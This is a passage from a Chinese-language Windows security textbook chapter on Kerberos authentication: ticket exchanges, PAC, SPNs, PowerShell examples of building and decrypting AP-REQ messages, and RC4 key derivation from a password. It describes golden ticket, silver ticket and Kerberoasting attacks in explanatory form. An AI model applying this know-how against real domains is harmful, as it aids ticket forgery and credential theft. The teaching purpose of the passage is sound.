虽然 TGT 有一个专门的名称，但它本质上仍是一张票据，其用途是向*票据授予服务（Ticket-Granting Service，TGS）*证明用户身份。TGS 负责为用户颁发访问网络服务时所需的票据。TGT 中包含用户身份信息，这些信息编码在*特权属性证书（Privilege Attribute Certificate，PAC）*中；此外，票据还包含一个随机生成、供 TGS 使用的会话密钥。稍后在“解密 AP-REQ 消息”一节中，我们会看到 PAC 的具体内容。

认证服务还会生成第二个数据结构，并使用用户的共享密钥对其加密。客户端解密后，可以从中读取票据相关信息，例如票据的有效期限。票据最终会过期，用户届时需要重新请求 TGT。这个加密数据结构还包含 TGT 中使用的会话密钥。

认证服务将加密后的 TGT 和第二个加密数据结构一起打包为*认证服务回复（Authentication Service Reply，AS-REP）*，然后发送给客户端 LSA❹。图 14-2 展示了 AS-REP 的消息结构。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-2.webp)

图 14-2：AS-REP 消息格式

LSA 收到 AS-REP 后，使用用户的共享密钥解密其中的加密数据，并从中提取会话密钥。能够成功解密，也表明 LSA 正在与正确的认证服务通信，因为其他服务器并不知道用户的共享密钥。

不过，此时 LSA 仍然无法直接读取用户的全部身份信息，因为这些信息保存在 PAC 中，而 PAC 位于加密的 TGT 内。要取得 PAC，LSA 必须向 TGS 请求一张面向自身的票据❺。

为此，LSA 将无法由客户端自行修改的 TGT，与目标服务的*服务主体名称（Service Principal Name，SPN）*一起放入请求中。SPN 通常采用以下形式：

~~~
服务类别/实例名称/服务名称
~~~

*服务类别*表示要访问的服务类型；*实例名称*表示服务运行所在的主机名或网络地址；最后的*服务名称*是可选字段，用于区分同一主机上的不同服务。

为了让 LSA 为自身请求票据，服务类别必须设置为 `HOST`，实例名称则设置为当前主机名，例如 *graphite.mineral.local*。组合后得到的 SPN 为：

~~~
HOST/graphite.mineral.local
~~~

你可能还记得，第 13 章介绍 NTLM 身份验证时也使用了这种字符串格式来指定目标名称。实际上，Windows 最初在 Kerberos 中使用这种格式，之后也将其应用到 NTLM，以尝试缓解 NTLM 中继攻击。

为了让服务器能够验证请求，LSA 还会生成一个与 TGT 关联的加密验证器。认证器（Authenticator）包含客户端身份、时间戳及微秒字段，可以包含子密钥、序列号等可选数据。TGS 交换的认证器还通过校验和绑定请求体；目标 SPN 位于请求体，不是认证器必有的独立字段。认证器由 TGT 会话密钥保护。

LSA 将 TGT、SPN 和认证器打包为*票据授予服务请求（Ticket-Granting Service Request，TGS-REQ）*，发送给 TGS。图 14-3 展示了该消息的结构。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-3.webp)

图 14-3：TGS-REQ 消息格式

TGS 收到 TGS-REQ 后，可以使用 `krbtgt` 账户的共享密钥解密 TGT，从中提取用户信息和会话密钥。随后，TGS 会检查票据是否过期或无效，例如用户是否被允许向该域或服务进行身份验证。

接下来，TGS 使用 TGT 中的会话密钥解密认证器，并检查其中的数据是否与请求中的相关信息匹配。这个过程直接证明请求方掌握对应的 TGT 会话密钥，能够构造与请求绑定的认证器，并非第二次直接验证用户密码或账户长期密钥。

TGS 还会检查认证器中的时间戳是否足够新。Windows 默认允许的时钟偏差通常为五分钟；如果认证器时间与 KDC 当前时间相差超过允许范围，无论时间过早还是过晚，请求都可能被拒绝。因此，客户端、服务器和域控制器之间保持时间同步对 Kerberos 身份验证至关重要。接收方还会使用重放检测机制识别重复的认证器。认证器中的序列号是可选字段，并非每张票据必有的唯一编号，也不是重放检测的唯一依据。参见 [RFC 4120：Replay Cache](https://www.rfc-editor.org/rfc/rfc4120.html)。

如果上述检查全部通过，TGS 就会在密钥数据库中查找请求的 SPN，并获取对应的服务密钥。从技术上说，每个 SPN 都可以拥有自己的密钥；但在 Active Directory 中，SPN 通常映射到用户账户或计算机账户。例如，`HOST/graphite.mineral.local` 这个 SPN 会映射到 *GRAPHITE* 计算机账户。

可以使用 `setspn` 工具，或 PowerShell 的 `Get-ADComputer` 命令，查询某个账户关联的 SPN。代码清单 14-1 展示了如何查看当前计算机账户的 SPN。

~~~
PS> Get-ADComputer -Identity $env:COMPUTERNAME -Properties ServicePrincipalNames | Select-Object -ExpandProperty ServicePrincipalNames
HOST/GRAPHITE
TERMSRV/GRAPHITE.mineral.local
RestrictedKrbHost/GRAPHITE.mineral.local
HOST/GRAPHITE.mineral.local
TERMSRV/GRAPHITE
RestrictedKrbHost/GRAPHITE
~~~

*代码清单 14-1：枚举映射到当前计算机账户的 SPN*

如果目标主机存在，TGS 就可以取得生成 HOST 服务票据所需的共享密钥。回到图 14-1，可以看到 TGS 会从解密后的 TGT 中取出 PAC，将其复制到新生成的服务票据中，并使用该 SPN 对应的服务密钥加密❻。

TGS 还生成独立的客户端加密回复部分，包含新的服务会话密钥，由 TGT 会话密钥或请求中提供的适用子会话密钥保护。随后，TGS 将新票据和加密数据打包为*票据授予服务回复（Ticket-Granting Service Reply，TGS-REP）*，并发送回客户端❼。图 14-4 展示了 TGS-REP 的消息结构。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-4.webp)

图 14-4：TGS-REP 消息格式

LSA 收到 TGS-REP 后，可以检查自己是否能够解密其中的加密数据，并确认返回的票据对应请求中的 HOST SPN。最后，在图 14-1 的步骤❽中，LSA 通过本机能够接受的 HOST 票据处理 PAC，将域身份和组信息与本地登录条件及安全策略结合，用于创建访问令牌（Access Token）。PAC 本身不是 Token 对象。至此，身份验证过程完成，用户已经通过身份验证，系统可以继续启动其登录会话、控制台会话和进程。

#### 黄金票据

Kerberos 协议依赖共享密钥的保密性。如果攻击者获取了共享密钥，或获取了能够派生这些密钥的密码，就可能自行生成包含任意安全信息的 Kerberos 票据。

黄金票据（Golden Ticket）攻击利用的正是这一点。当 `krbtgt` 账户的密钥泄露时，攻击者就可以伪造 TGT：在票据中放入自行构造的 PAC，再使用 `krbtgt` 密钥加密。之后，攻击者可以将伪造的 TGT 提交给 TGS，请求目标服务的服务票据。由于 TGT 使用了正确的密钥加密，TGS 会接受它，并根据 PAC 中声明的用户信息签发服务票据。例如，攻击者可以构造包含域管理员身份信息的 PAC，从而获得访问域内系统的高权限。

获取 `krbtgt` 密钥通常需要先控制域控制器，并从中提取该密钥。乍看之下，这似乎没有太大必要，因为一旦控制了域控制器，攻击者已经能够影响票据签发。但获取 `krbtgt` 密钥仍然具有额外价值：企业网络中可能部署了多台域控制器，而同一个域中的域控制器共享 `krbtgt` 密钥。攻击者因此可以先入侵防护最薄弱的域控制器，提取密钥，再利用该密钥扩大攻击范围，进一步危害域中的其他域控制器。

这也是 Microsoft 和安全行业建议定期轮换 `krbtgt` 密钥，并提供相应安全轮换脚本的原因。


#### 网络服务身份验证

交互式登录完成后，Kerberos 安全包可缓存与相应登录会话相关的 TGT 及其会话密钥，以及已经取得的其他服务票据及密钥。已有有效 TGT 凭据时，常规 TGS 交换不必重新取得账户长期密钥；长期凭据保存情况取决于登录方式和系统保护配置。

上一章讨论的SSPI API包含一个Kerberos安全包，该包处理网络服务身份验证过程，以根据服务的SPN检索有效票据。图14-5概述了获取网络服务票据的过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure14-5.webp)

图14-5：对网络服务的Kerberos身份验证

此身份验证过程涉及三个系统：客户端、服务器和KDC。客户端首先调用`InitializeSecurityContext` SSPI API，并传入用户凭据和网络服务的SPN❶。

在图14-5中，我们假设以已通过身份验证且缓存了TGT的现有用户身份发出身份验证请求。如果不是这种情况，并且我们指定了用户名和密码，LSA需要按照上一节概述的身份验证过程获取该用户的TGT。如果LSA已有有效的TGT，它可以向TGS发出请求，为指定的SPN获取新票据❷。

随后，TGS 使用本域 `krbtgt` 长期密钥打开 TGT，从中恢复 TGT 会话密钥，再验证认证器及请求绑定信息。这个阶段不必使用用户账户长期密钥。验证通过后，TGS 根据目标 SPN 查找对应的服务账户及其长期密钥；如果 SPN 无法解析或目标服务账户不存在，TGS 就会返回错误。需要区分的是，TGS 签发服务票据并不等于替应用检查用户能否读取某个文件、打开某个数据库或调用某个业务接口。常规资源授权仍由目标服务在验证 AP-REQ、建立安全上下文后，根据 PAC、访问令牌、本地策略和资源 ACL 等信息执行。TGS 还会检查适用的账户与票据策略，但这不是目标资源的 DACL 访问检查。如果签发条件满足，TGS 就会生成包含新票据的 TGS-REP，并返回给客户端 LSA❸。

与原始 TGT 一样，TGS 使用客户端无法读取的服务长期密钥加密服务票据；同时，它使用 TGT 会话密钥（或请求中适用的子会话密钥）加密另一段客户端可解密的数据，其中包含后续与服务通信所需的服务会话密钥。LSA 取得服务票据和会话密钥后，生成一个使用服务会话密钥加密的认证器，再将票据和认证器封装为*应用协议请求（AP-REQ）*消息。

AP-REQ 与 TGS-REQ 不是同一种消息结构。AP-REQ 由 `APOptions`、服务票据和认证器组成，用于向目标服务证明客户端身份并证明其掌握服务会话密钥；TGS-REQ 则包含面向 KDC 的请求主体（例如目标 SPN、票据选项和所需加密类型），并通过其中的 `PA-TGS-REQ` 预身份验证字段携带使用 TGT 的 AP-REQ。两者都使用“票据 + 认证器”这一概念，但票据的接收者、加密密钥和消息用途不同。

LSA 将 AP-REQ 返回给用户 ❹。此时，客户端应用程序重新获得认证过程的控制权，可以将 AP-REQ 封装到网络协议中并传输给服务器 ❺。服务器提取 AP-REQ，并通过 `AcceptSecurityContext` API 将其传递给自己的 LSA ❻。

服务端 Kerberos 安全包需要能够取得目标 SPN 对应的服务账户长期密钥。使用计算机账户身份的 SMB 等服务通常由系统安全上下文管理对应密钥，不代表应用直接读取计算机明文密码。若服务使用专用域账户或托管服务账户，SPN 应与实际接受票据的服务身份一致。

服务端解密票据，验证认证器及适用的 PAC 完整性与签发验证要求后，LSA 可依据 PAC 和本地策略建立安全上下文。PAC 验证要求取决于版本、服务类型和协议规则，不能简单假定某类服务总是跳过验证。若安全上下文支持模拟，网络服务可利用生成的令牌模拟客户端 ❼。

图 14-5 中的最后一步是可选的。默认情况下，服务器无需向客户端返回任何内容即可完成认证；它已拥有解密票据并让服务访问用户身份所需的一切。然而，您可能希望确保正在通信的服务器知道票据的密钥，而非冒名顶替。服务器证明自己知道加密密钥的一种方式是使用票据的会话密钥加密或签名某些内容，并将其返回给客户端。我们将这种做法称为*相互认证*。

Kerberos 使用*认证协议应答（AP-REP）*消息将此加密值发送回客户端 ❽。AP-REP 加密部分包含与客户端认证器对应的时间戳及微秒字段，并可包含子会话密钥和序列号。该部分由票据会话密钥保护。客户端验证关联信息，确认对端掌握相应会话密钥，从而完成相互认证。

银票与 Kerberoasting

银票（Silver Ticket）是一种范围比金票更受限的伪造服务票据。攻击者使用目标服务账户的长期密钥（而不是 `krbtgt` 密钥）自行构造并加密服务票据，因此通常不需要向 KDC 请求这张票据。攻击者还可以在 PAC 中放入伪造的用户和组信息；但这些信息能否被服务端接受，取决于服务端的 PAC 验证路径。

这里不能简单地说“服务运行在 SYSTEM 下就一定不验证 PAC”，也不能把 PAC 验证是否执行归结为某个单独注册表值。Windows 服务进程如果具有 `SeTcbPrivilege`，PAC 验证可能被跳过；Microsoft 明确指出，通常以 LocalSystem 身份运行的服务（例如 SMB 文件共享或 LDAP 服务）具有这一特权。任务计划程序启动的进程也是文档列出的可能跳过验证的情形。另一方面，PAC 验证对于会解释 PAC 并把其中授权信息继续交给其他服务的 Kerberos 应用尤其重要；自包含应用在特定条件下可以不执行这种额外验证。参见 [MS-APDS：Kerberos PAC Validation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-apds/e578677f-9a02-4f70-a03b-ee345c47ac7a) 和 [Microsoft：CVE-2024-26248 / CVE-2024-29056 PAC Validation changes](https://support.microsoft.com/en-gb/servicing/os/windows/2024/04/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056)。

还要注意 Windows 在 2024–2025 年更新了 PAC 验证与跨域过滤流程：2024 年 4 月起引入 Network Ticket Logon 验证路径；2025 年 1 月起，已更新环境默认进入强制模式，但此前设置的注册表值仍可能覆盖默认行为；2025 年 4 月起，旧的兼容模式配置不再受支持。此更新强化了需要执行 PAC 验证时的安全路径，但不代表所有服务都无条件执行 KDC PAC 验证；具有 TCB 特权等情况仍需单独判断。因此，分析银票风险时必须核对目标服务的运行身份、是否具有 `SeTcbPrivilege`、应用是否需要 PAC 验证，以及系统更新和策略状态，不能仅凭“服务账户是 SYSTEM”作绝对判断。

攻击者可能通过先前入侵服务器，从 LSA 中提取服务账户密钥；也可能尝试离线猜测服务账户密码。若服务长期使用未轮换的弱密码，密钥泄露会扩大伪造票据的风险。使用 gMSA、限制服务权限、保护 LSA 凭据，并按组织策略启用适用的 PAC 验证，是降低风险的重要措施。

另一种相关攻击称为 Kerberoasting。它利用 TGS-REP 中的服务票据加密部分由目标服务账户长期密钥保护这一事实。拥有有效域身份的攻击者可以请求其有权请求的服务票据，再对捕获的加密数据进行离线密码猜测。它与银票不同：Kerberoasting 的目标是恢复服务账户密钥，银票则是在已经掌握服务密钥后伪造服务票据。我们将在本章的实战示例中介绍 Kerberoasting。

#### 补充原理：从 Kerberos 凭据到 Windows 安全上下文

Kerberos 负责身份验证和会话密钥分配，Windows LSA 与安全参考监视器负责建立、使用和检查访问令牌。这是两个相互衔接而不相同的层次。

**同一条回复中为什么有两个加密结构？**

以普通同域密码认证为例，下表使用教学记号 K_user（用户长期密钥）、K_krbtgt（本域票据授予账户长期密钥）、K_service（服务账户长期密钥）、K_c,tgs（TGT 会话密钥）和 K_c,s（服务会话密钥）。

| 结构 | 保护该结构的密钥 | 分发的会话密钥 |
| --- | --- | --- |
| AS-REP 客户端加密回复 | K_user | K_c,tgs |
| TGT 加密部分 | K_krbtgt | K_c,tgs |
| TGS-REP 客户端加密回复 | K_c,tgs 或适用子会话密钥 | K_c,s |
| 普通服务票据加密部分 | K_service | K_c,s |
| TGS 请求认证器 | K_c,tgs | 可含子会话密钥 |
| AP-REQ 认证器 | K_c,s | 可含子会话密钥 |
| AP-REP 加密部分 | K_c,s | 可含子会话密钥 |

在 KDC-REP（AS-REP 或 TGS-REP）中，`ticket` 与外层 `enc-part` 是两个不同字段；Ticket 自己还有一个 `enc-part`。能解密 AS-REP 的客户端回复不等于能解密 TGT，能解密 TGS-REP 的客户端回复也不等于能打开服务票据。分析协议时首先要识别所观察的加密层次。

**LSA、SSPI、登录会话与票据缓存**

LSASS 承载 LSA 和身份验证组件。交互式登录建立具有登录标识符（Logon ID，LUID）的登录会话（Logon Session）。Kerberos 凭据缓存与相应登录会话相关联；同一计算机的不同登录会话可以拥有不同 Kerberos 凭据。

应用一般通过 SSPI 而不是自行实现 AS/TGS/AP。例如客户端调用 `InitializeSecurityContext`，目标服务通过 `AcceptSecurityContext` 处理认证令牌。Kerberos 安全包选择已有凭据或按需向 KDC 取得票据，并完成应用协议中的认证。SSPI 交换的认证令牌是网络协议数据，不是可直接供内核授权的 Access Token 句柄。

登录会话、Kerberos 缓存和访问令牌也是不同对象。访问令牌引用登录会话标识，不代表它将 TGT 或会话密钥直接保存于 Token 的 SID 或 Privileges 字段中。

**为什么 Windows 登录还要请求 HOST 服务票据？**

图 14-1 所示的普通 Windows 域交互式登录中，TGT 的加密部分由本域 krbtgt 密钥保护。客户端取得了 TGT 会话密钥，但无法直接读取 TGT 中的 PAC。本机通过请求面向自身 HOST 主体的服务票据，利用本机计算机账户的密钥接收可处理的票据授权信息。

这是 Windows 的交互式登录实现，而不是 RFC 4120 规定所有客户端每次 AS 交换后都必须申请自己的 HOST 票据。离线缓存登录、不同登录类型和系统版本可能采用不同路径。

**PAC 如何变成可以用于访问检查的身份？**

PAC（Privilege Attribute Certificate，特权属性证书）是 Microsoft Kerberos 扩展使用的授权数据结构，可表达域账户与组的 SID、组属性、声明和其他元数据。PAC 校验与签名用于验证其完整性和来源；不同票据场景的 PAC 内容可能不同。

Windows 构造访问令牌时还需考虑本地组、登录 SID、登录类型、账户权限、完整性级别和适用限制。令牌是由系统管理的安全对象，并非从票据中提取一段 PAC 字节就能直接作为内核令牌使用。

![Windows Kerberos、PAC 与访问检查](./image/diagrams/kerberos-pac-token-access.svg)

*补充示意图：域 KDC 提供身份与授权数据，目标系统建立安全上下文；访问检查还需要资源安全描述符与请求访问掩码。*

以 Alice 访问 FILE01 上的共享文件为例：

1. 客户端与服务完成 AP 交换，服务验证票据、认证器和适用 PAC 验证条件。
2. LSA 和系统安全机制依据验证后的身份、授权数据及本地策略建立安全上下文。
3. 在支持模拟的情况下，文件服务可代表客户端进行操作。
4. 文件打开请求触发适用的访问检查。访问检查考虑有效令牌、请求访问掩码、资源安全描述符、相关特权及完整性规则。
5. 仅当适用条件满足时才授予文件访问。身份验证成功不意味着文件授权成功。

目录中组成员关系发生变更时，也不能认为旧票据、已建立的访问令牌和应用会话会立即全部更新。应区分目录当前状态、KDC 签发时的授权数据、服务端已创建的 Token 和应用会话状态。

后续阅读跨域认证、委派及用户到用户认证时，应先确定消息所处的交换阶段、票据接收者、加密层、密钥持有者和验证目标。跨域改变信任路径，委派改变允许代表用户取得凭据的主体，用户到用户认证则是普通服务长期密钥保护方式之外的特殊情况。资源授权仍需单独检查。

参考：[RFC 4120](https://www.rfc-editor.org/rfc/rfc4120.html)、[MS-KILE](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/)、[MS-PAC 概述](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/54d570b1-fc54-4c54-8218-f770440ec334)、[Windows Kerberos 概述](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)。

### 在 PowerShell 中执行 Kerberos 身份验证

我们能从 PowerShell 中观察到多少网络服务身份验证过程？让我们来一探究竟。首先，我们获取凭据句柄，如 代码清单 14-2 所示。




```
❶ PS> $credout = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
❷ PS> $spn = "HOST/$env:COMPUTERNAME"
PS> $client = New-LsaClientContext -CredHandle $credout -Target $spn
PS> Format-LsaAuthToken -Token $client.Token
❸ <KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 5
❹ ServerName      : SRV_INST - HOST/GRAPHITE
Realm           : MINERAL.LOCAL
❺ Encryption Type : AES256_CTS_HMAC_SHA1_96
❻ Key Version     : 1
Cipher Text     :
00000000: B2 9F B5 0C 7E D9 C4 7F 4A DA 19 CB B4 98 AD 33
00000010: 20 3A 2E C3 35 0B F3 FE 2D FF A7 FD 00 2B F2 54
--snip--
00000410: B7 52 F1 0C 7F 0A C8 5E 87 AD 54 4A
❼ <Authenticator>
Encryption Type : AES256_CTS_HMAC_SHA1_96
Cipher Text     :
00000000: E4 E9 55 CB 40 41 27 05 D0 52 92 79 76 91 4D 8D
00000010: A1 F2 56 D1 23 1F BF EC 7A 60 14 0E 00 B6 AD 3D
--snip--
00000190: 04 D4 E4 5D 18 60 DB C5 FD
```


*代码清单 14-2：为 Kerberos 设置客户端身份验证上下文*

在此例中，我们指定了 Kerberos 包 ❶，而不是上一章中使用的 NTLM 包。一旦我们收到句柄，就可以创建客户端身份验证上下文。为此，我们必须指定一个要向其进行身份验证的 SPN；这里我选择了本地计算机上的 HOST SPN ❷。

此时，LSA 应使用先前协商的 TGT 获取服务的票据，并发送 TGS-REQ。如果 SPN 不正确或未知，TGS 将返回错误，LSA 在创建客户端身份验证上下文时会将该错误传递给我们。错误信息如下所示：


```
(0x80090303) - The specified target is unknown or unreachable
```


在 代码清单 14-2 中，我们唯一收到的是 AP-REQ ❸；我们没有收到 TGS-REQ 或 TGS-REP。由于我们格式化了 Kerberos 身份验证令牌的字段，我们只能看到明文可用的值。这包括一组当前设置为 None 的选项标志；其他值将指示请求的各种属性，我们将在讨论配置可选的双向身份验证时再回到这一点。

票据还包含目标 SPN 和领域 ❹，服务器需要这些信息来选择正确的共享加密密钥。您可以通过 SRV_INST 名称类型的存在来识别 SPN，该类型表示服务实例。

接下来，票据指定了加密参数。首先，它列出了用于加密和验证密文的算法。在此例中，它使用 AES 密文窃取模式（CTS），使用 256 位密钥进行加密，并使用截断为 96 位的 SHA1 HMAC 进行验证 ❺。表 14-1 显示了 Windows 使用的其他常见加密算法。

| 名称                    | 加密            | 验证                           |
| :---------------------- | :-------------- | :----------------------------- |
| AES256_CTS_HMAC_SHA1_96 | AES CTS 256 位  | SHA1 HMAC 截断为 96 位         |
| AES128_CTS_HMAC_SHA1_96 | AES CTS 128 位  | SHA1 HMAC 截断为 96 位         |
| DES_CBC_MD5             | DES 56 位       | MD5 HMAC                       |
| ARCFOUR_HMAC_MD5        | RC4             | MD5 HMAC                       |

请注意，票据包含密钥版本号（Key Version Number，KVNO）❻。它用于标识加密数据所使用的长期密钥版本，便于接收方在密钥更新或存在多个版本的情况下选择适当密钥。账户密码变更通常会引起相应密钥版本更新，但示例中的版本号 1 只表明所使用的密钥版本，不能仅凭这一值判断计算机账户从未更改过密码。

RFC 4120 将 EncryptedData 中的 KVNO 定义为可选字段。长期密钥保护的数据常带有该版本信息，而会话密钥保护的数据通常不需要它；但字段缺失本身不能证明使用了哪类密钥。在本例的普通服务认证中，票据由 KDC 使用服务账户长期密钥保护，客户端并没有使用计算机账户的长期密钥自行生成票据。

加密数据包含加密类型、可选密钥版本号和密文。客户端通常不能解密服务票据的受保护部分。票据之后是认证器（Authenticator）❼；在本次 AP 交换中，它由服务会话密钥保护，因此通常不需要长期密钥的版本信息。票据与认证器使用的密钥不同。

> 注意
>
> *在此例中，由于我们生成了针对当前运行计算机的票据，我们可以提取计算机账户加密密钥，无论是通过直接访问内存还是从注册表中的 MACHINE.ACC$ LSA 机密中获取。此过程不在本章讨论范围内。*

我们可以通过将客户端身份验证令牌传递给服务器身份验证上下文来完成身份验证过程，方式与在 第 13 章 中使用 NTLM 身份验证时相同。代码清单 14-3 演示了这一点。




```
PS> $credin = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Inbound
PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Token $client.Token
Exception calling "Continue" with "1" argument(s):
"(0x8009030C) - The logon attempt failed"
```


*代码清单 14-3：完成 Kerberos 身份验证*

我们首先设置服务器身份验证上下文，然后使用客户端的身份验证令牌更新该上下文。然而，当我们调用 `Update-LsaServerContext` PowerShell 命令时，身份验证失败并返回错误。也许这并不令人意外。只有 *Local System* 用户才能直接访问用于 HOST SPN 的计算机账户共享加密密钥。因此，当 LSA 验证 AP-REQ 时，它无法解密该请求并返回错误。

我们能否找到一个可以在本地协商的 SPN？Windows 指定了一个 RestrictedKrbHost 服务类。使用此服务类的本地计算机 SPN 映射到计算机账户，因此票据再次使用计算机账户的密钥进行加密。然而，LSA 会特殊对待该服务类，并允许系统上的任何用户解密它，这与 HOST 不同。当我们改用受限服务类执行命令时，得到如 代码清单 14-4 所示的输出。




```
PS> $credout = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
❶ PS> $spn = "RestrictedKrbHost/$env:COMPUTERNAME"
PS> $client = New-LsaClientContext -CredHandle $credout -Target $spn
PS> Format-LsaAuthToken -Token $client.Token
<KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 5
❷ ServerName      : SRV_INST - RestrictedKrbHost/GRAPHITE
--snip--

PS> $credin = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Inbound
PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> Use-NtObject($token = Get-LsaAccessToken $server) {
   Get-NtLogonSession $token | Format-Table
}
❸ LogonId           UserName      LogonType SessionId
-------           --------      --------- ---------
00000000-01214E12 MINERAL\alice Network   0
```


*代码清单 14-4：使用 RestrictedKrbHost SPN 进行身份验证*

在这里，我们将 SPN 更改为使用当前计算机名称的 RestrictedKrbHost 服务类 ❶。然后，我们完成身份验证，如 代码清单 14-2 和 14-3 所示。注意 AP-REQ 消息中提供的 SPN 变化 ❷。这次，当我们更新服务器身份验证上下文时，操作成功，因此我们可以提取生成的 Token 对象并显示登录会话 ❸。

在 代码清单 14-5 中，我们测试相互身份验证并查看返回的 AP-REP 消息。




```
❶ PS> $client = New-LsaClientContext -CredHandle $credout
-Target "RestrictedKrbHost/$env:COMPUTERNAME" -RequestAttribute MutualAuth
PS> Format-LsaAuthToken -Token $client.Token
<KerberosV5 KRB_AP_REQ>
❷ Options         : MutualAuthRequired
--snip--

PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> $ap_rep = $server.Token
PS> $ap_rep | Format-LsaAuthToken
❸ <KerberosV5 KRB_AP_REP>
<Encrypted Part>
❹ Encryption Type : AES256_CTS_HMAC_SHA1_96
Cipher Text     :
00000000: 32 E1 3F FC 25 70 51 29 51 AE 4E AC B9 BD 58 72
--snip--
```


*代码清单 14-5：启用相互身份验证*

我们通过在创建客户端身份验证上下文时指定 MutualAuth 请求属性标志来启用相互身份验证 ❶。在 AP-REQ 消息中，我们看到设置了 MutualAuthRequired 标志 ❷，这要求服务返回 AP-REP 消息。当我们格式化服务器的身份验证令牌时，我们看到 AP-REP 消息，其中仅包含一个加密值 ❸。加密密钥信息 ❹ 没有密钥版本号，因为这是由会话密钥加密的，而不是共享加密密钥。

### 解密 AP-REQ 消息

一旦收到 AP-REQ 消息，我们就需要对其进行解密。但到目前为止，我们在示例中加密所有票据时，使用的密钥都是从计算机密码派生出来的。虽然我们或许能够提取此密码用于解密操作，但这将需要大量额外的工作。那么，如何以最小的努力解密 AP-REQ 消息中的票据呢？

一种方法是指定一个 SPN，使得 TGS 使用我们自己的密码。然后，我们可以根据我们控制的账户密码派生加密密钥来解密票据。您可以使用 `setspn` 工具或 `Set-ADUser` PowerShell 命令为用户账户添加 SPN。这需要以域管理员身份执行；否则，您将没有必要的 Active Directory 访问权限来进行配置。以下命令为 *alice* 用户添加 SPN `HTTP/graphite`：


```
PS> Set-ADUser -Identity alice -ServicePrincipalNames @{Add="HTTP/graphite"}
```


您也可以通过将 `Add` 改为 `Remove` 来使用此命令移除 SPN。SPN 几乎可以是任意的，但最佳实践是坚持使用已知的服务类别和主机名。

现在，我们可以运行脚本，使用新的 SPN 执行身份验证。代码清单 14-6 显示了生成的 AP-REQ。




```
PS> $credout = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
PS> $client = New-LsaClientContext -CredHandle $credout -Target 
"HTTP/graphite"
PS> Format-LsaAuthToken -Token $client.Token
<KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 5
Server Name     : SRV_INST - HTTP/graphite
Realm           : MINERAL.LOCAL
Encryption Type : ARCFOUR_HMAC_MD5
Key Version     : 3
Cipher Text     :
00000000: 1A 33 03 E3 04 47 29 99 AF B5 E0 5B 6A A4 B0 D9
00000010: BA 7E 9F 84 C3 BD 09 62 57 B7 FB F7 86 3B D7 08
--snip--
00000410: AF 74 71 23 96 D6 30 01 05 9A 89 D7
<Authenticator>
Encryption Type : ARCFOUR_HMAC_MD5
Cipher Text     :
00000000: 72 30 A1 25 F1 CC DD B2 C2 7F 61 8B 36 F9 37 B5
00000010: 0C D8 17 6B BB 60 D3 04 6E 3A C4 67 68 3D 90 EE
--snip--
00000180: 5E 91 16 3A 5F 7B 96 35 91
```


*代码清单 14-6：针对 HTTP/graphite SPN 的 AP-REQ*

如果您检查此输出，会发现变化不大，但至少可以确认票据与我们指定的 SPN 相关。这意味着我们可以请求一个应映射到该用户的服务票据。另一个变化是示例中的票据加密类型从 AES 变为 RC4。应将这一结果理解为原实验环境中的行为，而不能认为给用户账户注册 SPN 就必然使用 RC4。实际加密类型取决于账户可用密钥、受支持的加密类型、KDC 策略及系统更新等条件。现代 Windows 域逐步限制 RC4，具体行为需以部署版本与实际签发结果为准。本例还显示了密钥版本号，用于识别保护票据的账户密钥版本。

在解密此票据之前，我们需要为加密算法生成一个密钥。生成 RC4 密钥很简单：我们只需计算其基于的 Unicode 密码的 MD4 哈希。我们此前已经接触过这种操作：此密钥与 NTLM 中使用的 NT 哈希完全相同，这并非巧合。当微软将 RC4 算法引入 Kerberos 时，它使用了 NT 哈希来支持现有用户，而无需他们更新密码以生成新的加密密钥。使用 RC4 算法还规避了涉及加密出口限制的难题。

如果我们提供用户的密码，就可以使用 `Get-KerberosKey` PowerShell 命令生成 RC4 Kerberos 密钥，如 代码清单 14-7 所示。




```
PS> $key = Get-KerberosKey -Password "AlicePassw0rd" -KeyType ARCFOUR_HMAC_MD5
-NameType SRV_INST -Principal "HTTP/graphite@mineral.local"
PS> $key.Key | Out-HexDump
C0 12 36 B2 39 0B 9E 82 EE FD 6E 8E 57 E5 1C E1
```


*代码清单 14-7：为 SPN 生成 RC4 Kerberos 密钥*

请注意，您必须使用运行示例时所用用户账户的有效密码。

生成 AES 密钥

从密码生成 RC4 密钥很容易，因为最终密钥不依赖其他信息。然而，这种设计导致了一些有趣的问题：例如，如果两个账户共享相同的密码，它们可以解密彼此的票据。此外，PowerShell 模块中的解密实现可以在主体不正确或密钥编号不匹配的情况下暴力破解密钥。

然而，AES 密钥则是另一回事。AES 使用基于密码的密钥派生函数 2（PBKDFv2）算法，根据密码计算一个中间密钥，然后使用此密钥生成最终密钥。PBKDFv2 需要三个值来生成中间密钥：密码、一个使密钥更难暴力破解的盐值，以及生成算法应执行的迭代次数。

